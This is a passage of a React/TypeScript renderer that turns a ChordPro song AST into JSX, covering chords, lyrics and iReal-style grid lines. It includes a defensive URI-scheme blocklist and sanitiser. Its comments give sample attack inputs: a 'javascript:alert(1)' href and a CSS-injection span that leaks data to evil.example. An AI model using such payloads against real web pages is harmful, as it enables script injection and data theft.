// AST → JSX walker for the ChordPro AST emitted by
// `@chordsketch/wasm`'s `parseChordpro` export.
//
// Mirrors the DOM structure produced by
// `chordsketch-render-html` (`crates/render-html/src/lib.rs`)
// closely enough that the existing CSS keyed off
// `.song`, `.line`, `.chord-block`, `.chord`, `.lyrics`,
// `.empty-line`, `.section-label`, `.comment`, `.comment-box`,
// `.chorus-recall`, `<section class="…">`, `<h1>`, `<h2>`,
// `<p class="meta">` continues to apply unchanged.
//
// The split between this file and `chordsketch-render-html` is
// architectural:
// React surfaces render AST → JSX directly, while
// `chordsketch-render-html` stays as the canonical static-HTML
// emitter for the CLI / FFI / GitHub Action surfaces.
//
// Sanitizer parity is enforced via `isSafeHref` below — the
// same URI-scheme blocklist the other surfaces are checked against
// through the shared corpus `tests/fixtures/uri-scheme-corpus.txt`
// (`javascript:`, `vbscript:`, `data:`, `file:`, `blob:`).
// Any new scheme added there MUST land in
// `DANGEROUS_URI_SCHEMES` here in the same PR: a scheme
// blocked on one surface but not the other is a security asymmetry.

import {
  Fragment,
  cloneElement,
  isValidElement,
  useEffect,
  useId,
  useMemo,
  useRef,
  useState,
} from 'react';
import type {
  AnimationEvent as ReactAnimationEvent,
  CSSProperties,
  DragEvent as ReactDragEvent,
  JSX,
  KeyboardEvent as ReactKeyboardEvent,
  MouseEvent as ReactMouseEvent,
  ReactNode,
} from 'react';

import { ChordDiagram } from './chord-diagram';
import { pulseElement } from './chord-pulse';
import type { ChordAudioConfig } from './use-chord-audio';

// Re-export so existing consumers (chord-sheet, renderer-preview,
// use-chord-editor, the package index) keep importing `ChordAudioConfig`
// from `chordpro-jsx`. The type now lives in the leaf `use-chord-audio`
// module so `<ChordDiagram>` can depend on it without forming an import
// cycle with this walker. See use-chord-audio.ts for the definition.
export type { ChordAudioConfig } from './use-chord-audio';

// Minimal `process.env.NODE_ENV` typing for dev-only assertions
// below — same pattern as `ireal-pro-editor.tsx` /
// `chord-textarea.tsx`. Bundlers (esbuild, Vite, webpack) replace
// the literal `process.env.NODE_ENV` token at build time, so the
// production bundle drops the dev-only branch entirely.
declare const process: { env: { NODE_ENV?: string } };
import {
  RoleIcon,
  TimeSignatureGlyph,
  unicodeAccidentals,
} from './music-glyphs';
import { KeySignatureButton } from './key-signature-button';
import { MetronomeButton } from './metronome-button';
import type {
  ChordproChord,
  ChordproDirective,
  ChordproDirectiveKind,
  ChordproImageAttributes,
  ChordproLine,
  ChordproLyricsLine,
  ChordproLyricsSegment,
  ChordproMetadata,
  ChordproSong,
  ChordproTextSpan,
} from './chordpro-ast';
import type {
  ChordDiagramInstrument,
  ChordDiagramOrientation,
} from './use-chord-diagram';
import { useChordDiagramPitches } from './use-chord-diagram';
import {
  buildChordNudge,
  chordLayoutForLine,
  findChordByOffsetOrdinal,
  repositionedChordOrdinal,
} from './chord-source-edit';
import type { ChordRepositionEvent } from './chord-source-edit';

// ---- Sanitiser helpers --------------------------------------------

// Sister-site list to the playground docs pipeline's scheme set; the Rust
// renderer keeps only fragment references (`svg_sanitize.rs`). Any new entry
// MUST land in both lists in the same PR, so the two surfaces
// never disagree on what is dangerous.
//
// - `javascript:` / `vbscript:` — code execution
// - `data:` — content injection
// - `file:` / `blob:` — local file access when the HTML is opened
//   as a local file
// - `mhtml:` — MIME HTML (IE-era; the static-HTML renderer also
//   blocks it explicitly even though `is_safe_image_src` would
//   reject it via its allowlist)
const DANGEROUS_URI_SCHEMES = [
  'javascript:',
  'vbscript:',
  'data:',
  'file:',
  'blob:',
  'mhtml:',
];

// Zero-width / format / bidi-override codepoints that browsers may
// render as invisible inside a URI scheme but which an attacker can
// use to split a blocked scheme name (e.g. `java\u{200B}script:` or
// `java\u{FEFF}script:`). Stripped before scheme comparison so the
// JSX-side blocklist matches the static-HTML renderer's filter byte
// for byte (`is_invisible_format_char` in `crates/render-html/src/lib.rs`).
function isInvisibleFormatChar(code: number): boolean {
  return (
    code === 0x00ad || // soft hyphen
    code === 0x200b || // zero-width space
    code === 0x200c || // zero-width non-joiner
    code === 0x200d || // zero-width joiner
    code === 0x200e || // left-to-right mark
    code === 0x200f || // right-to-left mark
    code === 0x2060 || // word joiner
    code === 0xfeff || // BOM
    (code >= 0x202a && code <= 0x202e) || // bidi embedding/override
    (code >= 0x2066 && code <= 0x2069) // isolate / pop directional
  );
}

// Mirrors `String::is_ascii_whitespace` + `is_ascii_control` from Rust.
function isAsciiWhitespace(code: number): boolean {
  return code === 0x09 || code === 0x0a || code === 0x0c || code === 0x0d || code === 0x20;
}
function isAsciiControl(code: number): boolean {
  return code < 0x20 || code === 0x7f;
}

// Rust's `str::trim_start` strips the full Unicode `White_Space`
// property — not just ASCII whitespace. The JS port has to cover
// the same set so an `href` like `\u{00A0}javascript:alert(1)`
// (NBSP-prefixed) reaches the same prefix-check state in both
// implementations. Covers every codepoint in the Unicode 16.0
// `White_Space` property; the 5 ASCII members are picked up by
// `isAsciiWhitespace` separately so this helper only needs the
// non-ASCII ones plus VT (`\u{000B}`) — the one ASCII codepoint
// in `White_Space` that Rust's `is_ascii_whitespace` does NOT
// flag (Rust's `is_ascii_whitespace` is a curated tab / LF / FF
// / CR / SP set; `char::is_whitespace` is the bigger set used by
// `trim_start`). Folding VT in here keeps the leading-strip
// behaviour byte-for-byte identical to Rust on the off chance
// someone hand-crafts a `\v`-prefixed payload.
function isUnicodeNonAsciiWhitespace(code: number): boolean {
  return (
    code === 0x000b || // vertical tab — in `char::is_whitespace`, not in `is_ascii_whitespace`
    code === 0x0085 || // NEL — next line
    code === 0x00a0 || // NBSP — no-break space
    code === 0x1680 || // ogham space mark
    (code >= 0x2000 && code <= 0x200a) || // en-quad … hair space
    code === 0x2028 || // line separator
    code === 0x2029 || // paragraph separator
    code === 0x202f || // narrow no-break space
    code === 0x205f || // medium mathematical space
    code === 0x3000 // ideographic space
  );
}

/**
 * Character references that a browser decodes inside an attribute value
 * before it reads the URL, and which can therefore spell part of a
 * scheme. Numeric references (with or without the closing `;`) are
 * decoded for every code point; of the named ones only those that stand
 * for a character a URL parser ignores (tab, newline), the colon, and
 * the five predefined names are listed. A reference outside the list is
 * left as written.
 */
const NAMED_CHAR_REFS: Record<string, string> = {
  Tab: '\t',
  NewLine: '\n',
  colon: ':',
  amp: '&',
  lt: '<',
  gt: '>',
  quot: '"',
  apos: "'",
};

function decodeCharRefs(value: string): string {
  // One pass, so `&amp;lt;` decodes to the text `&lt;`, as in a browser.
  return value.replace(
    /&(?:#[xX]([0-9A-Fa-f]+);?|#([0-9]+);?|([A-Za-z][A-Za-z0-9]*);)/g,
    (
      match: string,
      hex: string | undefined,
      dec: string | undefined,
      name: string | undefined,
    ): string => {
      if (name !== undefined) {
        return Object.prototype.hasOwnProperty.call(NAMED_CHAR_REFS, name)
          ? NAMED_CHAR_REFS[name]
          : match;
      }
      const code = hex !== undefined ? parseInt(hex, 16) : parseInt(dec as string, 10);
      // Out-of-range and surrogate references become U+FFFD in a browser.
      return code === 0 || code > 0x10ffff || (code >= 0xd800 && code <= 0xdfff)
        ? '\ufffd'
        : String.fromCodePoint(code);
    },
  );
}

/**
 * Returns true when `href` is safe to embed in an `href` / `src`
 * attribute.
 *
 * Agrees with the Rust check in `crates/render-html/src/svg_sanitize.rs`
 * on the shared corpus (`tests/fixtures/uri-scheme-corpus.txt`):
 *
 *   0. Decode character references (see `decodeCharRefs`).
 *   1. Trim leading whitespace (full Unicode `White_Space` set,
 *      matching `str::trim_start`).
 *   2. Drop every embedded ASCII whitespace, ASCII control, and
 *      Unicode invisible / format / bidi-override codepoint —
 *      these are the obfuscations browsers tolerate inside scheme
 *      names (`java​script:`, `java\tscript:`).
 *   3. `take(30)` significant chars so a payload padded with
 *      thousands of invisibles still hits the cap before the
 *      comparison runs.
 *   4. Lowercase.
 *   5. Prefix-check against `DANGEROUS_URI_SCHEMES`.
 *
 * Iterates with the string iterator (`for (const c of href)`) so
 * supplementary-plane codepoints count as one position against
 * the `take(30)` cap — `for (let i = 0; i < href.length; i++)`
 * would split astral codepoints into two UTF-16 code units and
 * diverge from Rust's `chars()` semantics on emoji-padded inputs.
 *
 * Any change here MUST land in the Rust function in the same PR
 * (sister-site parity).
 */
function isSafeHref(href: string): boolean {
  const out: string[] = [];
  let started = false;
  for (const ch of decodeCharRefs(href)) {
    if (out.length >= 30) break;
    const code = ch.codePointAt(0)!;
    if (!started) {
      if (isAsciiWhitespace(code) || isUnicodeNonAsciiWhitespace(code)) continue;
      started = true;
    }
    if (isAsciiWhitespace(code) || isAsciiControl(code) || isInvisibleFormatChar(code)) {
      continue;
    }
    out.push(ch);
  }
  const lower = out.join('').toLowerCase();
  return !DANGEROUS_URI_SCHEMES.some((scheme) => lower.startsWith(scheme));
}

// ---- Inline span rendering ----------------------------------------

function renderSpan(span: ChordproTextSpan, key: number): ReactNode {
  // Element choices match `crates/render-html/src/lib.rs::render_spans`
  // byte for byte (`<b>` / `<i>` / `<mark>` / `<span class="comment">`)
  // so the existing host-page CSS keyed off those selectors lights
  // up across both surfaces (sister-site parity).
  // The `b` / `i` choice over
  // the more "modern" `strong` / `em` is deliberate — a future
  // change MUST update both sites in lockstep.
  switch (span.kind) {
    case 'plain':
      return span.value;
    case 'bold':
      return <b key={key}>{span.children.map(renderSpan)}</b>;
    case 'italic':
      return <i key={key}>{span.children.map(renderSpan)}</i>;
    case 'highlight':
      return <mark key={key}>{span.children.map(renderSpan)}</mark>;
    case 'comment':
      return (
        <span key={key} className="comment">
          {span.children.map(renderSpan)}
        </span>
      );
    case 'span': {
      // Inline-markup `{span}` attribute values are caller-supplied
      // (they originate from the parsed ChordPro document), so
      // route every value through `sanitizeCssValue` before
      // committing it to the React `style` object. Sister-site to
      // `crates/render-html/src/lib.rs::render_spans`, which
      // filters every CSS value through the same allowlist
      // (alphanumeric + `# . - <space> , % +`) before writing it
      // into the inline `style="…"` attribute. Without this, a
      // ChordPro payload like
      // `{span foreground=red); background-image: url(//evil.example/?leak`
      // is harmless to React's per-property style API but creates
      // a sanitizer asymmetry between the two surfaces.
      const style: CSSProperties = {};
      if (span.attributes.fontFamily) {
        style.fontFamily = sanitizeCssValue(span.attributes.fontFamily);
      }
      if (span.attributes.size) style.fontSize = sanitizeCssValue(span.attributes.size);
      if (span.attributes.foreground) style.color = sanitizeCssValue(span.attributes.foreground);
      if (span.attributes.background) {
        style.backgroundColor = sanitizeCssValue(span.attributes.background);
      }
      if (span.attributes.weight) style.fontWeight = sanitizeCssValue(span.attributes.weight);
      if (span.attributes.style) style.fontStyle = sanitizeCssValue(span.attributes.style);
      return (
        <span key={key} style={style}>
          {span.children.map(renderSpan)}
        </span>
      );
    }
    default: {
      // Exhaustiveness guard — if a future Rust-side `TextSpan`
      // variant ships before the walker is taught to render it,
      // TypeScript flags the missing arm here at compile time
      // and the runtime falls back to a tagged placeholder
      // instead of silently rendering `undefined`. Both halves
      // matter: TS catches the lockstep regression on the
      // typechecking sister-site, while the placeholder makes
      // the missing rendering visible in the running app
      // instead of disappearing the lyric content.
      const _exhaustive: never = span;
      void _exhaustive;
      const unknownKind = (span as { kind?: string } | null | undefined)?.kind ?? 'unknown';
      if (typeof console !== 'undefined') {
        // eslint-disable-next-line no-console -- surfaces a missing renderer arm that the placeholder would otherwise hide
        console.warn(
          `[@chordsketch/react] AST walker has no renderer for TextSpan.kind="${unknownKind}" — placeholder emitted`,
        );
      }
      return (
        <span key={key} data-chordsketch-unknown-span={unknownKind} aria-hidden="true" />
      );
    }
  }
}

function renderSegmentText(segment: ChordproLyricsSegment): ReactNode {
  if (segment.spans.length > 0) {
    return segment.spans.map(renderSpan);
  }
  return segment.text;
}

/**
 * Render a lyric segment as a sequence of per-character spans
 * with optional caret and drop-target highlights.
 *
 * Per-character spans give two things the previous single-text-
 * node rendering could not:
 *
 * 1. **Precise caret placement.** The caret marker is rendered
 *    as a sibling between character spans at the given
 *    `caretCharOffset`. Inline flow positions it EXACTLY on a
 *    character boundary, regardless of proportional-font width
 *    variation — the previous `left: X%` approximation drifted
 *    onto a glyph for offsets near the line center.
 * 2. **Per-character drop highlight.** When the user drags a
 *    chord over a specific character, that character span picks
 *    up `lyric-char--drop-target` and its dashed crimson outline
 *    makes it unambiguous which character the chord will land
 *    above. Far more legible than a thin vertical bar at an
 *    approximate position.
 *
 * Segments that carry structured `{textfont}` spans
 * (`segment.spans.length > 0`) fall back to the simple span
 * renderer — those segments are a vanishingly small fraction of
 * real-world lyrics lines and don't need the affordance.
 */
function renderLyricsTextWithChars(
  segment: ChordproLyricsSegment,
  caretCharOffset: number | null,
  dropCharOffset: number | null,
): ReactNode {
  if (segment.spans.length > 0) {
    return segment.spans.map(renderSpan);
  }
  // Unicode-aware split so combining marks and surrogate pairs
  // stay grouped with their base character.
  const chars = Array.from(segment.text);
  const renderCaret = (key: string): JSX.Element => (
    <span key={key} className="caret-marker" aria-hidden="true" />
  );
  // Drop-target "after the last char" indicator: a zero-width
  // span with the same dashed outline pinned to the right edge.
  // Without this an offset past the segment end would not
  // highlight anything, leaving the user wondering where their
  // chord will land.
  const renderDropEnd = (): JSX.Element => (
    <span
      key="__drop-end"
      className="lyric-char lyric-char--drop-target lyric-char--drop-target-end"
      aria-hidden="true"
    >
      {'​'}
    </span>
  );
  const out: ReactNode[] = [];
  for (let i = 0; i < chars.length; i++) {
    if (caretCharOffset === i) {
      out.push(renderCaret(`__caret-${i}`));
    }
    const isDropTarget = dropCharOffset === i;
    out.push(
      <span
        key={i}
        className={
          isDropTarget ? 'lyric-char lyric-char--drop-target' : 'lyric-char'
        }
      >
        {chars[i]}
      </span>,
    );
  }
  if (caretCharOffset === chars.length) {
    out.push(renderCaret('__caret-end'));
  }
  if (dropCharOffset !== null && dropCharOffset >= chars.length) {
    out.push(renderDropEnd());
  }
  return out;
}

// ---- Chord rendering ----------------------------------------------

// `unicodeAccidentals` moved to the leaf `music-glyphs` module (#2658)
// so the `<KeySignatureButton>` audition control can share it without a
// circular import back into this walker. Re-exported here to preserve the
// `./chordpro-jsx` import path that `useChordEditor` and `<ChordSheet>`
// already use internally (it is not part of the package `index.ts`
// public surface).
export { unicodeAccidentals } from './music-glyphs';

function isAnnotationName(name: string): boolean {
  return name.length > 1 && name.startsWith('*');
}

function typesetChordName(name: string): string {
  return isAnnotationName(name) ? name.slice(1) : unicodeAccidentals(name);
}

function renderChord(chord: ChordproChord): string {
  return isAnnotationName(chord.name)
    ? chord.display ?? chord.name.slice(1)
    : unicodeAccidentals(chord.display ?? chord.name);
}

function sectionLabelValue(value: string | null): string | null {
  if (value === null) return null;
  let rest = value.trim();
  let label: string | null = null;
  let count = 0;
  let allQuoted = true;
  while (rest !== '') {
    const name = /^[A-Za-z][A-Za-z0-9_-]*/.exec(rest)?.[0];
    if (name === undefined) return value;
    let after = rest.slice(name.length).trimStart();
    if (!after.startsWith('=')) return value;
    after = after.slice(1).trimStart();
    const quote = after[0];
    if (quote === undefined) return value;
    let attribute: string;
    let tail: string;
    if (quote === '"' || quote === "'") {
      const close = after.indexOf(quote, 1);
      if (close < 0) return value;
      attribute = after.slice(1, close);
      tail = after.slice(close + 1);
    } else {
      allQuoted = false;
      const space = after.search(/\s/);
      const end = space < 0 ? after.length : space;
      attribute = after.slice(0, end);
      tail = after.slice(end);
    }
    if (tail !== '' && !/^\s/.test(tail)) return value;
    if (label === null && name.toLowerCase() === 'label') label = attribute;
    count += 1;
    rest = tail.trimStart();
  }
  if (label !== null) return label;
  return count > 0 && allQuoted ? null : value;
}

// ---- Grid line tokeniser ------------------------------------------

type GridToken =
  | { kind: 'repeat-start' } // `|:`
  | { kind: 'repeat-end' } // `:|`
  | { kind: 'repeat-both' } // `:|:` (combined repeat end + start)
  | { kind: 'double' } // `||`
  | { kind: 'final' } // `|.`
  | { kind: 'volta'; ending: number } // `|1`, `|2`
  | { kind: 'barline' } // bare `|`
  | { kind: 'cell'; names: string[] } // chord cell (may contain `~`-separated multi-chord)
  | { kind: 'percent1' } // `%` — repeat previous measure
  | { kind: 'percent2' } // `%%` — repeat previous two measures
  | { kind: 'continuation' } // `.`
  | { kind: 'no-chord' } // `n` (rare, but iRealPro convention)
  | { kind: 'space' };

/**
 * Single source of truth for cell-text terminator characters.
 *
 * The cell-text fallback in {@link tokenizeGridLine} reads a
 * run of characters NOT in this set. The dispatch above it
 * MUST handle every character in this set with a named branch
 * that advances the cursor unconditionally; otherwise the
 * outer loop pins on a head terminator nobody consumed (the
 * bug fixed in issue #2556).
 *
 * `:` is in the set because it is the head of the `:|` / `:|:`
 * repeat-end markers; a bare `:` not followed by `|` is
 * dialect garbage that the cell-text path drops via the
 * no-progress guard at the end of {@link tokenizeGridLine}.
 *
 * Sister-site: `DIALECT_TERMINATORS` in
 * `crates/chordpro/src/grid.rs`. The two sets MUST remain in
 * lockstep so the four rendering surfaces consume equivalent
 * token streams.
 */
const DIALECT_TERMINATOR_RE = /[\s|:]/;
function isDialectTerminator(ch: string): boolean {
  return DIALECT_TERMINATOR_RE.test(ch);
}

/**
 * Tokenise a ChordPro grid line into structured pieces the
 * walker can lay out as iReal Pro-style bars. Handles every
 * spec-defined barline marker (`|:` / `:|` / `:|:` / `||` /
 * `|.` / `|1` / `|2`), beat continuation (`.`), and the
 * spec-defined measure-repeat cells `%` (repeat previous
 * measure) and `%%` (repeat previous two measures).
 *
 * Cells (chord names + strum tokens + custom dialect tokens)
 * are emitted as `{ kind: 'cell', names: [...] }`; the names
 * array carries the `~`-separated parts so a `C~G` cell
 * yields `names: ['C', 'G']`. The renderer decides chord-vs-
 * strum rendering by inspecting the row's first cell
 * (a leading `s` / `S` marks a strum row).
 *
 * Anything else that survives falls through as a single-name
 * cell carrying the raw text — unrecognised dialect tokens
 * (`~ux`, `d+`, etc.) still render visibly without crashing
 * the tokeniser.
 */
export function tokenizeGridLine(input: string): GridToken[] {
  const out: GridToken[] = [];
  let i = 0;
  while (i < input.length) {
    const ch = input[i]!;
    if (ch === ' ' || ch === '\t') {
      // Coalesce whitespace runs into one "space" token — the
      // CSS handles the visual gap, we don't need N adjacent
      // spaces in the DOM.
      while (i < input.length && (input[i] === ' ' || input[i] === '\t')) i++;
      out.push({ kind: 'space' });
      continue;
    }
    if (ch === '|') {
      const next = input[i + 1];
      if (next === ':') {
        out.push({ kind: 'repeat-start' });
        i += 2;
        continue;
      }
      if (next === '.') {
        out.push({ kind: 'final' });
        i += 2;
        continue;
      }
      if (next === '|') {
        out.push({ kind: 'double' });
        i += 2;
        continue;
      }
      if (next != null && /[1-9]/.test(next)) {
        out.push({ kind: 'volta', ending: Number.parseInt(next, 10) });
        i += 2;
        continue;
      }
      out.push({ kind: 'barline' });
      i += 1;
      continue;
    }
    if (ch === ':' && input[i + 1] === '|') {
      // `:|:` is the combined end-of-repeat + start-of-repeat
      // marker (a single visual glyph in standard notation).
      // Must be checked BEFORE the bare `:|` arm so the
      // trailing `:` is consumed in the same token.
      if (input[i + 2] === ':') {
        out.push({ kind: 'repeat-both' });
        i += 3;
        continue;
      }
      out.push({ kind: 'repeat-end' });
      i += 2;
      continue;
    }
    // Standalone `%` / `%%` measure-repeat markers. Spec-
    // defined: `%` repeats the previous measure, `%%` repeats
    // the previous two measures. They occupy a cell slot in
    // their own right, so they parse here ahead of the
    // generic cell-text path.
    if (ch === '%') {
      if (input[i + 1] === '%') {
        out.push({ kind: 'percent2' });
        i += 2;
        continue;
      }
      out.push({ kind: 'percent1' });
      i += 1;
      continue;
    }
    if (ch === '.') {
      out.push({ kind: 'continuation' });
      i += 1;
      continue;
    }
    if (ch === 'n' && (i + 1 >= input.length || /[\s|]/.test(input[i + 1]!))) {
      out.push({ kind: 'no-chord' });
      i += 1;
      continue;
    }
    // Cell-text fallback: read a run of non-terminator
    // characters. Chord brackets `[X]` are unwrapped below.
    let j = i;
    while (j < input.length && !isDialectTerminator(input[j]!)) j++;
    if (j === i) {
      // Head char is a terminator the dispatch above did not
      // consume. Drop it and advance.
      //
      // The assertion is a postcondition invariant: the inner
      // `while` exits with zero progress only when
      // `isDialectTerminator(input[i])` is already true (that
      // is the loop exit condition). It fires if a future
      // refactor decouples the while condition from
      // `isDialectTerminator`. Regression protection for the
      // "new terminator without a dispatch branch" scenario
      // (issue #2556 class) comes from the property test.
      //
      // Sister-site: same guard in `tokenize_grid_line`.
      if (process.env.NODE_ENV !== 'production') {
        // eslint-disable-next-line no-console -- development-only invariant check, stripped from production builds
        console.assert(
          isDialectTerminator(input[i]!),
          `tokenizeGridLine no-progress guard: non-terminator char ${JSON.stringify(input[i])} must not reach this branch`,
        );
      }
      i += 1;
      continue;
    }
    let raw = input.slice(i, j);
    if (raw.startsWith('[') && raw.endsWith(']')) {
      raw = raw.slice(1, -1);
    }
    if (raw.length > 0) {
      // Split on `~` to surface the spec's cell-internal
      // multi-chord separator. `C~G` → ['C', 'G']. Bare
      // tokens with no `~` produce a single-element array.
      // Empty parts (from a leading or trailing `~`) are
      // preserved as empty strings — the renderer can decide
      // how to display them (typically an anticipation tick).
      const names = raw.split('~');
      out.push({ kind: 'cell', names });
    }
    i = j;
  }
  return out;
}

/**
 * Render a `{start_of_grid}` body line as a structured row of
 * bars + barlines + chord cells. Sister-site to the Rust HTML
 * renderer — the markup matches what `crates/render-html`'s
 * grid-line emitter produces so both surfaces pick up the same
 * `.grid-*` CSS rules.
 */
function renderGridLine(
  line: ChordproLyricsLine,
  key: number,
  lineStyle: CSSProperties | null,
  chordStyle: CSSProperties | null,
): JSX.Element {
  // Reconstruct the raw source text from the AST. Chord segments
  // re-acquire their `[name]` brackets so the tokeniser can
  // recognise them; pure-text segments pass through verbatim.
  const raw = line.segments
    .map((s) => {
      if (s.chord) {
        return `[${s.chord.name}]${s.text}`;
      }
      return s.text;
    })
    .join('');
  const tokens = tokenizeGridLine(raw);

  // Split the flat token stream into three buckets:
  //
  // 1. `labelTokens` — content BEFORE the first barline. These
  //    are dialect "row labels" (e.g. `A`, `Coda`) commonly
  //    seen at the start of a grid row in jazz lead-sheet
  //    style. Not formally in the ChordPro spec but widely
  //    used; rendered as a left-side label cell.
  // 2. `bodyTokens` — the actual bar/cell stream between the
  //    first and last barlines.
  // 3. `commentTokens` — content AFTER the last barline. These
  //    are dialect "trailing comments" (e.g. `repeat 4 times`)
  //    that annotate the row's musical meaning. Rendered as a
  //    right-side comment cell.
  const BARLINE_KINDS: Array<GridToken['kind']> = [
    'barline',
    'repeat-start',
    'repeat-end',
    'repeat-both',
    'double',
    'final',
    'volta',
  ];
  const firstBar = tokens.findIndex((t) => BARLINE_KINDS.includes(t.kind));
  const lastBar = (() => {
    for (let i = tokens.length - 1; i >= 0; i--) {
      if (BARLINE_KINDS.includes(tokens[i]!.kind)) return i;
    }
    return -1;
  })();
  const labelTokens = firstBar > 0 ? tokens.slice(0, firstBar) : [];
  const bodyTokens =
    firstBar >= 0 && lastBar >= firstBar ? tokens.slice(firstBar, lastBar + 1) : tokens;
  const commentTokens = lastBar >= 0 && lastBar < tokens.length - 1
    ? tokens.slice(lastBar + 1)
    : [];

  // Strum row detection: a `s` / `S` cell IMMEDIATELY after the
  // opening barline marks the row as a strum-pattern row (per
  // the ChordPro spec's strum-row convention). Detect by
  // scanning bodyTokens — skip the leading barline + any space,
  // then check if the next cell's first name is `s` / `S`.
  let isStrumRow = false;
  let strumMarkerIndex = -1;
  for (let i = 0; i < bodyTokens.length; i++) {
    const t = bodyTokens[i]!;
    if (BARLINE_KINDS.includes(t.kind)) continue;
    if (t.kind === 'space') continue;
    if (t.kind === 'cell' && t.names.length === 1 && /^[sS]$/.test(t.names[0]!)) {
      isStrumRow = true;
      strumMarkerIndex = i;
    }
    break;
  }

  // Drop the `s` strum-row marker from the body stream — it's
  // not a musical cell, just a row-type marker.
  const renderableBody = isStrumRow
    ? bodyTokens.filter((_, i) => i !== strumMarkerIndex)
    : bodyTokens;

  // Group the body stream into bars + barlines. Each cell-bearing
  // token (cell / percent1 / percent2 / continuation / no-chord)
  // contributes a beat slot to the current bar; barline tokens
  // flush the current bar and emit a marker.
  type BeatSlot =
    | { kind: 'chord'; names: string[] }
    | { kind: 'strum'; raw: string }
    | { kind: 'continuation' }
    | { kind: 'percent1' }
    | { kind: 'percent2' };
  type Bar = { kind: 'bar'; beats: BeatSlot[]; noChord: boolean };
  // A barline-kind marker can carry an optional `voltas` overlay
  // (one or more ending numbers when the source has `:| |2` or
  // `:| |2 |3`). The standalone `volta` marker is a separate
  // shape used only when a volta cell is at row start without a
  // preceding barline. Modelling these as two parallel union
  // members keeps "standalone volta carrying its own overlay"
  // unrepresentable at compile time and removes the need for
  // any field-write cast.
  type BarlineKind =
    | 'barline'
    | 'double'
    | 'final'
    | 'repeat-start'
    | 'repeat-end'
    | 'repeat-both';
  type BarlineMarker = { kind: BarlineKind; voltas?: number[] };
  type StandaloneVolta = { kind: 'volta'; ending: number };
  type Marker = BarlineMarker | StandaloneVolta;
  type Cell = Bar | Marker;
  const cells: Cell[] = [];
  let current: Bar | null = null;
  const ensureBar = (): Bar => {
    if (!current) current = { kind: 'bar', beats: [], noChord: false };
    return current;
  };
  const flush = () => {
    if (current && (current.beats.length > 0 || current.noChord)) {
      cells.push(current);
    }
    current = null;
  };
  for (const tok of renderableBody) {
    switch (tok.kind) {
      case 'space':
        // No content; ignore — whitespace is presentation only.
        break;
      case 'cell':
        if (isStrumRow) {
          ensureBar().beats.push({ kind: 'strum', raw: tok.names.join('~') });
        } else {
          ensureBar().beats.push({ kind: 'chord', names: tok.names });
        }
        break;
      case 'percent1':
        ensureBar().beats.push({ kind: 'percent1' });
        break;
      case 'percent2':
        ensureBar().beats.push({ kind: 'percent2' });
        break;
      case 'continuation':
        // A `.` beat keeps the previous chord ringing — emit a
        // continuation slot so the bar layout still allocates
        // space for this beat.
        ensureBar().beats.push({ kind: 'continuation' });
        break;
      case 'no-chord':
        ensureBar().noChord = true;
        break;
      case 'repeat-start':
      case 'repeat-end':
      case 'repeat-both':
      case 'double':
      case 'final':
      case 'volta':
      case 'barline':
        flush();
        cells.push(tok);
        break;
    }
  }
  flush();

  // Collapse `[non-volta-marker, volta+]` runs into the host
  // marker, which then carries the volta endings as an overlay.
  // A run is one non-volta marker immediately followed by ANY
  // number of volta cells (`:| |1 |2 |3 Am`). Multiple-volta
  // chains land on a SINGLE overlay (`1.2.3.`) because the
  // engraving convention is one bracket per barline position,
  // even when several endings start there. A run with a single
  // trailing volta (`:| |2`) is the common case. After this
  // pass, NO `volta` cell follows a non-volta marker — any
  // surviving `volta` cell is at row start with no preceding
  // marker (e.g. the lead `|1` of `|1 Em . :|`).
  for (let i = 0; i < cells.length; i++) {
    const here = cells[i]!;
    if (here.kind === 'bar' || here.kind === 'volta') continue;
    const endings: number[] = [];
    let j = i + 1;
    while (j < cells.length) {
      const next = cells[j]!;
      if (next.kind !== 'volta') break;
      endings.push(next.ending);
      j++;
    }
    if (endings.length > 0) {
      cells.splice(i + 1, endings.length);
      here.voltas = endings;
    }
  }

  // Expand `%%` (repeat-previous-two-bars) into a `%` mark in
  // its own bar PLUS a `%` mark in the next bar. The chosen
  // engraving convention is one single-bar mark per repeated
  // bar rather than a straddle glyph across the barline.
  //
  // Three precondition cases the expansion handles explicitly
  // so a malformed source never silently mis-renders:
  //
  // 1. NO PRIOR BAR (`%%` is the first bar of the section) —
  //    nothing to repeat. The `%%` survives unrewritten and
  //    `renderBeat` paints a real 2-bar repeat glyph as a
  //    "best available representation" rather than a `%`
  //    that lies about what's being repeated.
  // 2. NO NEXT BAR (`%%` is the last bar of the row) — same
  //    handling as #1. The `%%` survives.
  // 3. NEXT BAR HAS CONTENT — leave the `%%` intact (don't
  //    half-rewrite by replacing only the current bar) and
  //    let `renderBeat` paint the 2-bar glyph. This makes
  //    the malformed source visually distinct from the
  //    well-formed `%% .` pattern.
  //
  // A bar can contain multiple `%%` beats (`| %% %% |` —
  // rare but legal). Every percent2 in the bar gets rewritten,
  // not just the first one.
  const hasPriorBar = (idx: number): boolean => {
    for (let k = idx - 1; k >= 0; k--) {
      if (cells[k]!.kind === 'bar') return true;
    }
    return false;
  };
  const findNextBar = (idx: number): number => {
    for (let k = idx + 1; k < cells.length; k++) {
      if (cells[k]!.kind === 'bar') return k;
    }
    return -1;
  };
  for (let i = 0; i < cells.length; i++) {
    const cell = cells[i]!;
    if (cell.kind !== 'bar') continue;
    if (!cell.beats.some((b) => b.kind === 'percent2')) continue;
    if (!hasPriorBar(i)) continue;
    const nextBarIdx = findNextBar(i);
    if (nextBarIdx === -1) continue;
    const next = cells[nextBarIdx] as Bar;
    const nextHasContent = next.beats.some(
      (b) => b.kind === 'chord' || b.kind === 'strum' || b.kind === 'percent1' || b.kind === 'percent2',
    );
    if (nextHasContent) continue;
    cell.beats = cell.beats.map((b) =>
      b.kind === 'percent2' ? { kind: 'percent1' } : b,
    );
    next.beats = [{ kind: 'percent1' }];
  }

  // Volta bracket overlay that a non-volta marker can carry
  // when collapsed from a `[marker, volta]` source pair. The
  // bracket positions absolute against its host marker; the
  // host must be `position: relative` (provided by the
  // `.grid-barline` CSS rule).
  // L-shape volta bracket: the horizontal cap and the vertical
  // leg are both drawn as the bracket box's own border edges
  // (`border-top` + `border-left`), so the leg is naturally
  // continuous with the host barline beneath it. The label
  // ("1." / "2.") tucks inside the L's corner.
  // Render the volta-ending overlay (`1.`, `1.2.`, `1.2.3.` for
  // a single or chained ending list). Returns `null` when the
  // endings array is empty so the caller can splat the result
  // unconditionally.
  const renderVoltaOverlay = (endings: number[]): JSX.Element | null => {
    if (endings.length === 0) return null;
    const label = endings.map((n) => `${n}.`).join('');
    const ariaParts = endings.map((n) => `${n} ending`).join(' and ');
    return (
      <span className="grid-volta__bracket" role="note" aria-label={ariaParts}>
